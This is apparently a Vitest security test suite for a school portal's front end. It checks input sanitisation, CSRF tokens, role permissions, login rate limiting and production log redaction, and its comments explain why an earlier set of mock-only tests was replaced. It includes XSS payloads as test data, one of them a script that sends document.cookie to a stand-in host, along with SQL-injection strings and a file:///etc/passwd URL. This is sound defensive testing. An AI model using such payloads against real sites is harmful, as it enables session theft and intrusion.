/**
 * Security Tests — Penetration Testing (portal surface)
 *
 * WHAT THIS FILE USED TO BE, AND WHY THAT WAS WORSE THAN NOTHING
 * -------------------------------------------------------------
 * Three of its sections — "Authorization Bypass Attempts", "Rate Limiting" and
 * "Data Exposure" — declared `vi.mock('@/lib/authorization/checkPermissions')`
 * and `vi.mock('@/lib/rate-limiter')` at the top of the file and then asserted
 * against those stubs. `requirePermission` "rejected" because the test itself
 * wrote `mockRejectedValue(new Error('Permission denied'))`; the brute-force
 * test asserted `expect(rateLimiter).toBeDefined()` on an object literal three
 * lines above it. Deleting every authorization check in the portal would not
 * have reddened one of them. A further three tests were tautologies —
 * `expect(escaped).toBeDefined()` / `typeof sanitized === 'string'` on
 * functions whose return type is `string` — so the path-traversal and
 * SQL-injection "coverage" was a type annotation restated at runtime.
 *
 * WHAT REPLACED THEM
 * ------------------
 * Every test below imports real portal modules and asserts on their real
 * behaviour. Where a network boundary has to be stubbed (Supabase auth, the
 * NestJS client) the stub is a SPY, never the oracle: the assertion is on what
 * the product did — which call it made, which call it refused to make — not on
 * a value the test handed itself.
 *
 * WHAT A PORTAL UNIT TEST CANNOT PROVE, AND WHERE THOSE INVARIANTS LIVE
 * --------------------------------------------------------------------
 *  - Cross-tenant reads/writes and IDOR. Enforced server-side: the backend
 *    Prisma client connects as service_role and BYPASSES RLS, so the explicit
 *    `tenant_id` in every WHERE is the isolation, backed by the backend guards.
 *    Probed live by apps/portal/e2e/tenant-isolation.spec.ts.
 *  - Auth bypass, forged/expired JWTs, security headers, error-page leakage:
 *    apps/portal/e2e/security.spec.ts. NOTE those probes currently take the
 *    honest NOT VERIFIED path — apps/portal/e2e/require-api.ts skips (loudly,
 *    with a `not-verified` annotation) when no API answers, because the CI e2e
 *    job starts only the Vite dev server. They become real the moment CI runs
 *    a backend with `E2E_REQUIRE_API=true`, which turns an unreachable API into
 *    a failure instead of a skip.
 *  - SQL injection. The portal never builds SQL; the backend uses Prisma
 *    parameterised queries. `escapeSQLWildcards` is a LIKE-wildcard escaper for
 *    search boxes, not an injection defence, and is asserted as such below.
 *  - Path traversal on file paths. Enforced in the backend at
 *    backend/src/files/path-safety.helper.ts:166 (`assertSafeTenantPath` hard-
 *    rejects `..`, a leading `/`, backslashes and NUL bytes before the
 *    tenant-prefix check). The deleted portal test "verified" that
 *    `sanitizeString('../../../etc/passwd')` returns a non-empty string, which
 *    it does — unchanged.
 */

import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import {
  sanitizeString,
  isValidEmail,
  sanitizeUrl,
  escapeSQLWildcards,
} from '@/lib/security';
import {
  sanitizeInput,
  sanitizeObject,
  sanitizeSearchQuery,
  validateEmail,
  validateUrl,
} from '@/lib/input-sanitization';
import { generateCsrfToken, validateCsrfToken } from '@/lib/csrf';
import { checkRolePermission } from '@/lib/authorization/checkPermissions';
import { RateLimiter } from '@/lib/rate-limiter';
import { signInUser } from '@/contexts/auth-helpers';
import { supabase } from '@/integrations/supabase/client';

/**
 * Derived from the function under test rather than imported: the `AppRole`
 * alias the product uses lives behind `@/types/roles`, a path that does not
 * resolve (src/types/roles.ts does not exist — checkPermissions.ts:8 and two
 * other test files carry the same dangling import). Deriving it here keeps this
 * file honest under `tsc` and pins the role list to the real signature.
 */
type AppRole = Parameters<typeof checkRolePermission>[0][number];

/**
 * Transport stubs only. `backendApi` is the HTTP client, `supabase.auth` is the
 * identity provider, `securityAuditLogger` posts audit rows — all three are the
 * far side of a network boundary a unit test cannot cross. Nothing under test
 * is mocked: checkPermissions, the rate limiter and signInUser are the real
 * modules.
 *
 * The file-level supabase mock deliberately REPLACES the one in
 * src/tests/setup/setup-tests.ts, whose `signInWithPassword` implements its own
 * fake lockout after five attempts. Asserting against that would have been the
 * original sin of this file all over again — the mock answering for the
 * product. Here sign-in always fails identically, and the lockout is proven by
 * the product declining to call it a sixth time.
 */
vi.mock('@/lib/api/backendApi', () => ({
  backendApi: {
    get: vi.fn(),
    post: vi.fn(),
    put: vi.fn(),
    patch: vi.fn(),
    delete: vi.fn(),
  },
}));

vi.mock('@/integrations/supabase/client', () => ({
  supabase: {
    auth: {
      signInWithPassword: vi.fn(async () => ({
        data: { user: null, session: null },
        error: { message: 'Invalid login credentials', name: 'AuthApiError', status: 400 },
      })),
      getUser: vi.fn(async () => ({ data: { user: null }, error: null })),
    },
  },
}));

vi.mock('@/lib/auth/securityAuditLogger', () => ({
  logLoginSuccess: vi.fn(async () => undefined),
  logLoginFailure: vi.fn(async () => undefined),
  logLogout: vi.fn(async () => undefined),
}));

describe('Security Tests - Penetration Testing', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    // The CSRF token and the rate-limit counters are persisted through
    // secureStorage, which is localStorage-backed under jsdom. Leaking either
    // between tests would let one test's state answer the next one's question.
    localStorage.clear();
  });

  describe('XSS Prevention', () => {
    /**
     * Payloads are pushed through the functions the portal actually calls on
     * user input: SecureForm and the search boxes go through
     * `sanitizeInput`/`sanitizeObject` in @/lib/input-sanitization, which
     * delegate to `sanitizeString`.
     */
    const XSS_PAYLOADS = [
      '<script>alert("XSS")</script>',
      '<img src="x" onerror="alert(1)">',
      '<svg/onload=alert(1)>',
      '<iframe src="javascript:alert(1)"></iframe>',
      '"><script>fetch("//evil.test?c="+document.cookie)</script>',
      '<body onload=alert(1)>',
    ];

    it.each(XSS_PAYLOADS)('strips tag delimiters and handlers from %s', (payload) => {
      const sanitized = sanitizeString(payload);

      expect(sanitized).not.toContain('<');
      expect(sanitized).not.toContain('>');
      expect(sanitized).not.toMatch(/on\w+\s*=/i);
      expect(sanitized.toLowerCase()).not.toContain('javascript:');
    });

    it('applies the same stripping through sanitizeInput, the form entry point', () => {
      expect(sanitizeInput('<script>alert(1)</script>')).toBe('scriptalert(1)/script');
      expect(sanitizeInput('  <b>Grace</b>  ')).toBe('bGrace/b');
    });

    it('sanitizes every string in a submitted form object, including nested ones', () => {
      const submitted = sanitizeObject({
        fullName: '<script>alert(1)</script>Grace',
        notes: '<img src=x onerror="steal()">',
        guardian: { name: '<b>Amina</b>', phone: '+254712345678' },
        tags: ['<i>day</i>', 'boarder'],
        age: 12,
      });

      expect(submitted.fullName).toBe('scriptalert(1)/scriptGrace');
      expect(submitted.notes).not.toMatch(/on\w+\s*=/i);
      expect((submitted.guardian as { name: string }).name).toBe('bAmina/b');
      expect((submitted.tags as string[])[0]).toBe('iday/i');
      // Non-strings must survive untouched — a sanitizer that nulls everything
      // would pass the assertions above and break every form in the portal.
      expect(submitted.age).toBe(12);
      expect((submitted.guardian as { phone: string }).phone).toBe('+254712345678');
    });

    it('preserves benign input verbatim', () => {
      // Guards against the degenerate "return empty string" implementation
      // that would satisfy every not-toContain assertion above.
      expect(sanitizeString('Kwame Nkrumah Secondary — Form 4B')).toBe(
        'Kwame Nkrumah Secondary — Form 4B',
      );
    });

    it('rejects script-bearing URL schemes and keeps http(s)', () => {
      expect(sanitizeUrl('javascript:alert("XSS")')).toBeNull();
      expect(sanitizeUrl('JavaScript:alert(1)')).toBeNull();
      expect(sanitizeUrl('data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==')).toBeNull();
      expect(sanitizeUrl('vbscript:msgbox(1)')).toBeNull();
      expect(sanitizeUrl('file:///etc/passwd')).toBeNull();
      expect(sanitizeUrl('not a url at all')).toBeNull();

      expect(sanitizeUrl('https://brightpath.africa/fees')).toBe('https://brightpath.africa/fees');
      expect(validateUrl('javascript:alert(1)')).toEqual({
        valid: false,
        sanitized: null,
        error: 'Invalid or unsafe URL',
      });
      expect(validateUrl('https://brightpath.africa/').valid).toBe(true);
    });
  });

  describe('Search input reaching a LIKE query', () => {
    /**
     * Honest scope: this is wildcard containment, not injection defence. A
     * search term of `%` or `_` left unescaped turns a targeted lookup into a
     * full-table scan (and, on a shared search endpoint, into an enumeration
     * primitive). Injection itself is impossible from here — the portal builds
     * no SQL, and the backend uses Prisma parameterised queries.
     */
    it('escapes LIKE wildcards so a search term cannot widen the query', () => {
      expect(escapeSQLWildcards('%')).toBe('\\%');
      expect(escapeSQLWildcards('_')).toBe('\\_');
      expect(escapeSQLWildcards('%_admin_%')).toBe('\\%\\_admin\\_\\%');
      expect(escapeSQLWildcards('Grace Owusu')).toBe('Grace Owusu');
    });

    it('sanitizeSearchQuery both strips markup and escapes wildcards', () => {
      // The composed pipeline the search boxes call — order matters, so assert
      // the composition, not each half.
      expect(sanitizeSearchQuery('<script>%_</script>')).toBe('script\\%\\_/script');
      expect(sanitizeSearchQuery("'; DROP TABLE students; --")).toBe(
        "'; DROP TABLE students; --",
      );
      // ^ Unchanged, and that is CORRECT: escaping quotes here would corrupt
      //   legitimate names like O'Brien. The apostrophe is inert because the
      //   value travels as a bound parameter, never as SQL text.
    });
  });

  describe('CSRF Protection', () => {
    it('issues a 256-bit hex token', async () => {
      const token = await generateCsrfToken();
      expect(token).toMatch(/^[0-9a-f]{64}$/);
    });

    it('accepts the token it issued', async () => {
      const token = await generateCsrfToken();
      await expect(validateCsrfToken(token)).resolves.toBe(true);
    });

    it('rejects a forged token', async () => {
      await generateCsrfToken();
      await expect(validateCsrfToken('invalid-token-123')).resolves.toBe(false);
    });

    it('rejects a token altered by a single character', async () => {
      const token = await generateCsrfToken();
      const flipped = (token[0] === 'a' ? 'b' : 'a') + token.slice(1);

      expect(flipped).toHaveLength(token.length); // same length: not a length check
      await expect(validateCsrfToken(flipped)).resolves.toBe(false);
    });

    it('rejects an empty token even when one is stored', async () => {
      await generateCsrfToken();
      await expect(validateCsrfToken('')).resolves.toBe(false);
    });

    it('rejects any token when none has been issued', async () => {
      await expect(validateCsrfToken('a'.repeat(64))).resolves.toBe(false);
    });

    it('rotates: issuing a new token invalidates the previous one', async () => {
      const first = await generateCsrfToken();
      const second = await generateCsrfToken();

      expect(second).not.toBe(first);
      await expect(validateCsrfToken(second)).resolves.toBe(true);
      await expect(validateCsrfToken(first)).resolves.toBe(false);
    });
  });

  describe('Input Validation', () => {
    it('rejects invalid email formats', () => {
      const invalidEmails = [
        'not-an-email',
        '@example.com',
        'user@',
        'user@.com',
        'user..name@example.com',
        'user name@example.com',
        'admin@<script>alert(1)</script>',
        "'; DROP TABLE users; --@example.com",
      ];

      invalidEmails.forEach((email) => {
        expect(isValidEmail(email), `expected ${email} to be rejected`).toBe(false);
      });
    });

    it('accepts valid email formats', () => {
      const validEmails = [
        'user@example.com',
        'user.name@example.com',
        'user+tag@example.co.uk',
        'head.teacher@school.ac.ke',
      ];

      validEmails.forEach((email) => {
        expect(isValidEmail(email), `expected ${email} to be accepted`).toBe(true);
      });
    });

    it('validateEmail normalises case and reports the failure reason', () => {
      expect(validateEmail('  Head.Teacher@School.AC.KE ')).toEqual({
        valid: true,
        sanitized: 'head.teacher@school.ac.ke',
      });
      expect(validateEmail('<script>@x')).toEqual({
        valid: false,
        sanitized: 'script@x',
        error: 'Invalid email format',
      });
    });
  });

  describe('Authorization: the client-side role gate', () => {
    /**
     * `checkRolePermission` is the pure, real matrix the portal uses to decide
     * what to render and which mutations to offer. It is the first of the three
     * layers CLAUDE.md mandates (client guard → backend guard → RLS); the other
     * two cannot be reached from a unit test, which is why the API call the
     * portal makes is asserted below rather than its verdict.
     */
    const NON_DELETING_ROLES: AppRole[] = [
      'teacher',
      'parent',
      'student',
      'finance',
      'hod',
      'exam_officer',
      'principal',
      'org_admin',
    ];

    it.each(NON_DELETING_ROLES)('denies %s the right to delete students', (role) => {
      expect(checkRolePermission([role], 'delete', 'students')).toBe(false);
    });

    it('grants the roles that legitimately hold each permission', () => {
      // Without these, a matrix that returned false for everything would pass
      // the denial cases above while breaking the whole product.
      expect(checkRolePermission(['owner'], 'delete', 'students')).toBe(true);
      expect(checkRolePermission(['teacher'], 'create', 'attendance')).toBe(true);
      expect(checkRolePermission(['finance'], 'delete', 'invoices')).toBe(true);
      expect(checkRolePermission(['principal'], 'release', 'grades')).toBe(true);
      expect(checkRolePermission(['student'], 'read', 'grades')).toBe(true);
    });

    it('confines a role to its own entities', () => {
      expect(checkRolePermission(['finance'], 'delete', 'grades')).toBe(false);
      expect(checkRolePermission(['teacher'], 'create', 'invoices')).toBe(false);
      expect(checkRolePermission(['parent'], 'create', 'grades')).toBe(false);
      expect(checkRolePermission(['student'], 'update', 'attendance')).toBe(false);
      expect(checkRolePermission(['hod'], 'delete', 'grades')).toBe(false);
    });

    it('does not escalate when low-privilege roles are combined', () => {
      expect(checkRolePermission(['student', 'parent'], 'delete', 'students')).toBe(false);
      expect(checkRolePermission(['student', 'parent', 'teacher'], 'delete', 'invoices')).toBe(
        false,
      );
    });

    it('denies when the role list is empty or unrecognised', () => {
      expect(checkRolePermission([], 'read', 'students')).toBe(false);
      expect(checkRolePermission(['super_user' as AppRole], 'read', 'students')).toBe(false);
    });

    it('honours the platform_admin wildcard', () => {
      expect(checkRolePermission(['platform_admin'], 'delete', 'anything_at_all')).toBe(true);
    });
  });

  /**
   * The server round-trip half of authorization — that `checkPermission` POSTs
   * to /auth/permissions/check with the right payload, fails CLOSED when the
   * call errors, and that `requirePermission` throws the backend's reason — is
   * already covered against the real module, not a stub, at
   * src/tests/lib/authorization/checkPermissions.test.ts:59 (payload), :73
   * (fail-closed) and :149-175 (requirePermission both ways). Re-asserting it
   * here would add maintenance without adding signal, so it is deliberately not
   * duplicated. Verified by mutation: breaking the fail-closed branch reddens
   * that file.
   */

  describe('Rate Limiting: brute force against the real login helper', () => {
    /**
     * `signInUser` is the portal's only password entry point (AuthContext
     * constructs `new RateLimiter("login", 5, 15 * 60 * 1000)` and passes it
     * in — src/contexts/AuthContext.tsx:59). The limiter here is the real
     * @/lib/rate-limiter class over real localStorage.
     *
     * The assertion is on the call count of the identity provider: after five
     * attempts the product must stop reaching it. That cannot be satisfied by
     * anything the stub returns.
     */
    const attacker = 'victim@school.ac.ke';

    const attempt = () =>
      signInUser(attacker, 'guess', new RateLimiter('login', 5, 15 * 60 * 1000));

    it('lets the first five attempts through to the identity provider', async () => {
      for (let i = 0; i < 5; i++) {
        const { error } = await attempt();
        expect(error?.message).toBe('Invalid login credentials');
      }

      expect(supabase.auth.signInWithPassword).toHaveBeenCalledTimes(5);
    });

    it('blocks the sixth attempt without touching the identity provider', async () => {
      for (let i = 0; i < 5; i++) await attempt();
      vi.mocked(supabase.auth.signInWithPassword).mockClear();

      const { error } = await attempt();

      expect(error?.message).toBe('Too many login attempts. Please try again in 15 minutes.');
      expect(supabase.auth.signInWithPassword).not.toHaveBeenCalled();
    });

    it('counts per identifier, so one locked account cannot lock the school out', async () => {
      for (let i = 0; i < 6; i++) await attempt();
      vi.mocked(supabase.auth.signInWithPassword).mockClear();

      const { error } = await signInUser(
        'someone.else@school.ac.ke',
        'guess',
        new RateLimiter('login', 5, 15 * 60 * 1000),
      );

      expect(error?.message).toBe('Invalid login credentials');
      expect(supabase.auth.signInWithPassword).toHaveBeenCalledTimes(1);
    });

    it('is case-insensitive, so re-casing the email does not reset the counter', async () => {
      for (let i = 0; i < 5; i++) await attempt();
      vi.mocked(supabase.auth.signInWithPassword).mockClear();

      const { error } = await signInUser(
        attacker.toUpperCase(),
        'guess',
        new RateLimiter('login', 5, 15 * 60 * 1000),
      );

      expect(error?.message).toBe('Too many login attempts. Please try again in 15 minutes.');
      expect(supabase.auth.signInWithPassword).not.toHaveBeenCalled();
    });

    it('reports every failure to the security audit log', async () => {
      const { logLoginFailure } = await import('@/lib/auth/securityAuditLogger');

      await attempt();

      expect(logLoginFailure).toHaveBeenCalledWith(attacker, 'Invalid login credentials');
    });
  });

  describe('Data Exposure: production log redaction', () => {
    /**
     * `redactSensitive` in src/lib/production-logger.ts:26 is only reachable in
     * production builds (`isProduction ? args.map(redactSensitive) : args`), so
     * the module is re-imported with import.meta.env.PROD stubbed. Without
     * that, the dev branch runs and the redaction is never exercised — which is
     * how the old "should not expose sensitive data" test managed to assert
     * only `typeof sanitized === 'string'`.
     *
     * DEFECT FOUND WHILE WRITING THIS (out of scope for this file, reported
     * upward, NOT fixed here): production-logger.ts:37 lowercases the key and
     * then tests `SENSITIVE_KEYS.some(sk => keyLower.includes(sk))` against a
     * list that still holds camelCase needles. `'apikey'.includes('apiKey')` is
     * false, so the entries `apiKey` (line 15) and `consumerKey` (line 18) can
     * never match: an object logged as `{ apiKey }` or `{ consumerKey }` is
     * printed in clear in production. Their snake_case twins do match, which is
     * why the assertions below use `api_key` — pinning what is genuinely
     * enforced today rather than the intent. `consumerSecret` survives only
     * incidentally, because `'secret'` is also in the list.
     */
    afterEach(() => {
      vi.unstubAllEnvs();
      vi.resetModules();
    });

    async function loadProdConsole() {
      vi.resetModules();
      vi.stubEnv('PROD', true);
      vi.stubEnv('DEV', false);
      return (await import('@/lib/production-logger')).prodConsole;
    }

    it('redacts credentials and keys from error logs in production', async () => {
      const prodConsole = await loadProdConsole();
      const spy = vi.spyOn(console, 'error').mockImplementation(() => undefined);

      try {
        prodConsole.error('Login failed', {
          email: 'head@school.ac.ke',
          password: 'hunter2-plaintext',
          api_key: 'stripe-live-key-never-log-me',
          mpesa: { consumer_secret: 'daraja-secret', shortcode: '174379' },
        });

        const logged = JSON.stringify(spy.mock.calls);
        expect(logged).not.toContain('hunter2-plaintext');
        expect(logged).not.toContain('stripe-live-key-never-log-me');
        expect(logged).not.toContain('daraja-secret');
        expect(logged).toContain('[REDACTED]');
        // Non-sensitive context must survive, or the log is useless and the
        // assertions above would pass on an implementation that drops all args.
        expect(logged).toContain('head@school.ac.ke');
        expect(logged).toContain('174379');
        expect(logged).toContain('Login failed');
      } finally {
        spy.mockRestore();
      }
    });

    it('redacts warnings in production too', async () => {
      const prodConsole = await loadProdConsole();
      const spy = vi.spyOn(console, 'warn').mockImplementation(() => undefined);

      try {
        prodConsole.warn('Token refresh failed', { authorization: 'bearer-session-token-value' });

        const logged = JSON.stringify(spy.mock.calls);
        expect(logged).not.toContain('bearer-session-token-value');
        expect(logged).toContain('[REDACTED]');
      } finally {
        spy.mockRestore();
      }
    });
  });
});
